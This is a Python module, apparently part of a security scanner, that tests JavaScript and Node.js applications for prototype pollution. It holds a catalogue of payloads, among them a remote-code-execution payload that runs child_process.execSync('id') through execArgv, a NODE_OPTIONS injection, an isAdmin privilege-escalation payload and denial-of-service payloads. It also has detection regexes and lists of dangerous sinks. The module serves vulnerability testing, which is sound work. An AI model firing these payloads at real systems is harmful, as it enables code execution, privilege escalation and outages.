"""Prototype Pollution detection for JavaScript/Node.js applications."""

from __future__ import annotations

import json
import re
from dataclasses import dataclass
from enum import StrEnum
from typing import Any, cast


class PrototypePollutionVector(StrEnum):
    """Types of prototype pollution vectors."""
    OBJECT_MERGE = "object_merge"
    OBJECT_ASSIGN = "object_assign"
    JQUERY_EXTEND = "jquery_extend"
    LODASH_MERGE = "lodash_merge"
    LODASH_DEFAULTS = "lodash_defaults"
    LODASH_DEFAULTS_DEEP = "lodash_defaultsDeep"
    RECURSIVE_MERGE = "recursive_merge"
    CONSTRUCTOR_POLLUTION = "constructor_pollution"
    PROTO_POLLUTION = "proto_pollution"
    DEFINE_PROPERTY = "define_property"
    OBJECT_CREATE = "object_create"


@dataclass
class PrototypePollutionPayload:
    """A prototype pollution payload."""
    name: str
    vector: PrototypePollutionVector
    payload: dict[str, Any]
    description: str
    requires_user_input: bool = True
    rce_potential: bool = False
    dos_potential: bool = False


@dataclass
class PrototypePollutionResult:
    """Result of prototype pollution test."""
    vulnerable: bool
    vector: PrototypePollutionVector | None
    payload_used: dict | None
    polluted_property: str | None
    evidence: str | None
    confidence: int
    rce_confirmed: bool = False
    dos_confirmed: bool = False


# Comprehensive prototype pollution payloads
PROTOTYPE_POLLUTION_PAYLOADS: list[PrototypePollutionPayload] = [
    # Basic __proto__ pollution
    PrototypePollutionPayload(
        name="basic_proto_pollution",
        vector=PrototypePollutionVector.PROTO_POLLUTION,
        payload={"__proto__": {"polluted": "yes"}},
        description="Basic __proto__ property pollution",
    ),
    PrototypePollutionPayload(
        name="constructor_proto_pollution",
        vector=PrototypePollutionVector.CONSTRUCTOR_POLLUTION,
        payload={"constructor": {"prototype": {"polluted": "yes"}}},
        description="Constructor.prototype pollution",
    ),
    PrototypePollutionPayload(
        name="proto_proto_pollution",
        vector=PrototypePollutionVector.PROTO_POLLUTION,
        payload={"__proto__": {"__proto__": {"polluted": "yes"}}},
        description="Nested __proto__ pollution",
    ),

    # Object merge pollution
    PrototypePollutionPayload(
        name="object_merge_pollution",
        vector=PrototypePollutionVector.OBJECT_MERGE,
        payload={"__proto__": {"isAdmin": True}},
        description="Pollute via object merge to escalate privileges",
        rce_potential=False,
    ),
    PrototypePollutionPayload(
        name="object_merge_rce",
        vector=PrototypePollutionVector.OBJECT_MERGE,
        payload={"__proto__": {"execArgv": ["-e", "require('child_process').execSync('id')"]}},
        description="RCE via Node.js execArgv pollution",
        rce_potential=True,
    ),

    # jQuery.extend pollution
    PrototypePollutionPayload(
        name="jquery_extend_pollution",
        vector=PrototypePollutionVector.JQUERY_EXTEND,
        payload={"__proto__": {"jqueryPolluted": True}},
        description="jQuery.extend() deep merge pollution",
    ),
    PrototypePollutionPayload(
        name="jquery_extend_rce",
        vector=PrototypePollutionVector.JQUERY_EXTEND,
        payload={"__proto__": {"$.ajax": "polluted"}},
        description="Pollute jQuery.ajax for XSS/RCE",
        rce_potential=True,
    ),

    # Lodash.merge pollution
    PrototypePollutionPayload(
        name="lodash_merge_pollution",
        vector=PrototypePollutionVector.LODASH_MERGE,
        payload={"__proto__": {"lodashPolluted": True}},
        description="Lodash merge pollution",
    ),
    PrototypePollutionPayload(
        name="lodash_defaults_pollution",
        vector=PrototypePollutionVector.LODASH_DEFAULTS,
        payload={"__proto__": {"lodashDefaultsPolluted": True}},
        description="Lodash defaults pollution",
    ),
    PrototypePollutionPayload(
        name="lodash_defaults_deep_pollution",
        vector=PrototypePollutionVector.LODASH_DEFAULTS_DEEP,
        payload={"__proto__": {"lodashDeepPolluted": True}},
        description="Lodash defaultsDeep pollution",
    ),

    # Recursive merge pollution
    PrototypePollutionPayload(
        name="recursive_merge_pollution",
        vector=PrototypePollutionVector.RECURSIVE_MERGE,
        payload={"a": {"__proto__": {"recursivePolluted": True}}},
        description="Deep recursive merge pollution",
    ),

    # RCE payloads
    PrototypePollutionPayload(
        name="rce_env_pollution",
        vector=PrototypePollutionVector.OBJECT_MERGE,
        payload={"__proto__": {"NODE_OPTIONS": "--require /proc/self/environ"}},
        description="RCE via NODE_OPTIONS environment pollution",
        rce_potential=True,
    ),
    PrototypePollutionPayload(
        name="rce_proto_require",
        vector=PrototypePollutionVector.PROTO_POLLUTION,
        payload={"__proto__": {"require": lambda x: "polluted"}},
        description="Pollute require function (may not serialize)",
        rce_potential=True,
    ),

    # DoS payloads
    PrototypePollutionPayload(
        name="dos_toString_pollution",
        vector=PrototypePollutionVector.PROTO_POLLUTION,
        payload={"__proto__": {"toString": "polluted"}},
        description="DoS by polluting toString",
        dos_potential=True,
    ),
    PrototypePollutionPayload(
        name="dos_hasOwnProperty_pollution",
        vector=PrototypePollutionVector.PROTO_POLLUTION,
        payload={"__proto__": {"hasOwnProperty": "polluted"}},
        description="DoS by polluting hasOwnProperty",
        dos_potential=True,
    ),
    PrototypePollutionPayload(
        name="dos_constructor_pollution",
        vector=PrototypePollutionVector.CONSTRUCTOR_POLLUTION,
        payload={"constructor": {"prototype": {"toString": 1}}},
        description="DoS by polluting constructor.prototype.toString",
        dos_potential=True,
    ),

    # JSON input pollution (for APIs)
    PrototypePollutionPayload(
        name="json_proto_pollution",
        vector=PrototypePollutionVector.PROTO_POLLUTION,
        payload={"__proto__": {"jsonPolluted": True}},
        description="Prototype pollution via JSON input",
    ),
    PrototypePollutionPayload(
        name="json_constructor_pollution",
        vector=PrototypePollutionVector.CONSTRUCTOR_POLLUTION,
        payload={"constructor": {"prototype": {"jsonConstructorPolluted": True}}},
        description="Constructor pollution via JSON",
    ),

    # Array pollution
    PrototypePollutionPayload(
        name="array_proto_pollution",
        vector=PrototypePollutionVector.PROTO_POLLUTION,
        payload=cast(dict[str, Any], [{"__proto__": {"arrayPolluted": True}}]),
        description="Array-based prototype pollution",
    ),

    # Nested object pollution
    PrototypePollutionPayload(
        name="nested_proto_pollution",
        vector=PrototypePollutionVector.RECURSIVE_MERGE,
        payload={"user": {"profile": {"__proto__": {"nestedPolluted": True}}}},
        description="Deep nested object pollution",
    ),
]


# Detection patterns for prototype pollution in responses
POLLUTION_DETECTION_PATTERNS = [
    r"polluted",
    r"__proto__",
    r"constructor.*prototype",
    r"Object\.prototype",
    r"polluted.*yes",
    r"isAdmin.*true",
]


# Vulnerable library versions (known CVEs)
VULNERABLE_LIBRARIES = {
    "lodash": {
        "merge": "<4.17.21",
        "defaultsDeep": "<4.17.21",
        "mergeWith": "<4.17.21",
    },
    "jquery": {
        "extend": "<3.4.0",
    },
    "merge": {
        "merge": "<2.1.1",
    },
    "deepmerge": {
        "deepmerge": "<4.2.2",
    },
    "hoek": {
        "merge": "<5.0.3",
    },
    "underscore": {
        "extend": "<1.13.1",
    },
}


def detect_pollution_in_response(response_text: str, payload: dict) -> bool:
    """Check if prototype pollution occurred in response."""
    # Check for direct reflection of polluted property
    for key, value in flatten_dict(payload).items():
        if "proto" in key.lower() or "constructor" in key.lower():
            if str(value) in response_text:
                return True

    # Check for pollution indicators
    for pattern in POLLUTION_DETECTION_PATTERNS:
        if re.search(pattern, response_text, re.IGNORECASE):
            return True

    return False


def flatten_dict(d: dict, parent_key: str = "", sep: str = ".") -> dict:
    """Flatten nested dictionary."""
    items: list[tuple[str, Any]] = []
    for k, v in d.items():
        new_key = f"{parent_key}{sep}{k}" if parent_key else k
        if isinstance(v, dict):
            items.extend(flatten_dict(v, new_key, sep=sep).items())
        else:
            items.append((new_key, v))
    return dict(items)


def generate_pollution_test_payloads() -> list[dict[str, Any] | str]:
    """Generate test payloads for prototype pollution testing."""
    payloads: list[dict[str, Any] | str] = []

    # Basic pollution tests
    for pp in PROTOTYPE_POLLUTION_PAYLOADS:
        if not pp.rce_potential and not pp.dos_potential:
            payloads.append(pp.payload)

    # Add stringified versions for form/JSON body testing
    for pp in PROTOTYPE_POLLUTION_PAYLOADS:
        if not pp.rce_potential and not pp.dos_potential:
            payloads.append(json.dumps(pp.payload))

    return payloads


def check_library_version(library: str, version: str) -> dict[str, Any]:
    """Check if library version is vulnerable to prototype pollution."""
    if library not in VULNERABLE_LIBRARIES:
        return {"vulnerable": False, "library": library, "version": version}

    vuln_info = VULNERABLE_LIBRARIES[library]
    results: dict[str, Any] = {"vulnerable": False, "library": library, "version": version, "details": []}

    for func, vuln_version in vuln_info.items():
        # Simple version comparison (would use packaging.version in production)
        if version_compare(version, vuln_version) < 0:
            results["vulnerable"] = True
            results["details"].append({
                "function": func,
                "fixed_version": vuln_version,
                "current_version": version,
            })

    return results


def version_compare(v1: str, v2: str) -> int:
    """Compare two version strings. Returns -1 if v1 < v2, 0 if equal, 1 if v1 > v2."""
    # Strip comparison operators
    v1_clean = v1.lstrip("<=>! ")
    v2_clean = v2.lstrip("<=>! ")

    try:
        from packaging import version
        v1_parsed = version.parse(v1_clean)
        v2_parsed = version.parse(v2_clean)
        if v1_parsed < v2_parsed:
            return -1
        elif v1_parsed > v2_parsed:
            return 1
        return 0
    except Exception:
        # Fallback simple comparison
        v1_parts = [int(x) for x in v1_clean.split(".") if x.isdigit()]
        v2_parts = [int(x) for x in v2_clean.split(".") if x.isdigit()]
        for a, b in zip(v1_parts, v2_parts, strict=False):
            if a < b:
                return -1
            elif a > b:
                return 1
        if len(v1_parts) < len(v2_parts):
            return -1
        elif len(v1_parts) > len(v2_parts):
            return 1
        return 0


# Client-side prototype pollution detection (for DOM XSS)
CLIENT_SIDE_POLLUTION_SINKS = [
    "innerHTML",
    "outerHTML",
    "document.write",
    "document.writeln",
    "eval",
    "setTimeout",
    "setInterval",
    "Function",
    "location",
    "location.href",
    "location.hash",
    "location.search",
    "navigator.sendBeacon",
    "$.html",
    "$.append",
    "$.prepend",
    "$.after",
    "$.before",
    "element.src",
    "element.href",
    "element.action",
    "form.action",
]


def detect_client_side_sinks(js_code: str) -> list[dict]:
    """Detect potential client-side prototype pollution sinks."""
    sinks = []
    for sink in CLIENT_SIDE_POLLUTION_SINKS:
        pattern = re.compile(rf"{re.escape(sink)}", re.IGNORECASE)
        matches = [(m.start(), m.group()) for m in pattern.finditer(js_code)]
        if matches:
            sinks.append({
                "sink": sink,
                "occurrences": len(matches),
                "positions": [m[0] for m in matches],
            })
    return sinks


# Server-side prototype pollution sinks (Node.js)
SERVER_SIDE_SINKS = [
    "child_process.exec",
    "child_process.execSync",
    "child_process.spawn",
    "child_process.spawnSync",
    "process.execArgv",
    "require",
    "eval",
    "vm.runInThisContext",
    "vm.runInNewContext",
    "Function",
    "setTimeout",
    "setInterval",
    "process.mainModule.require",
    "global.process.mainModule.require",
]


def detect_server_side_sinks(js_code: str) -> list[dict]:
    """Detect potential server-side prototype pollution sinks."""
    sinks = []
    for sink in SERVER_SIDE_SINKS:
        pattern = re.compile(rf"{re.escape(sink)}", re.IGNORECASE)
        matches = [(m.start(), m.group()) for m in pattern.finditer(js_code)]
        if matches:
            sinks.append({
                "sink": sink,
                "occurrences": len(matches),
                "positions": [m[0] for m in matches],
            })
    return sinks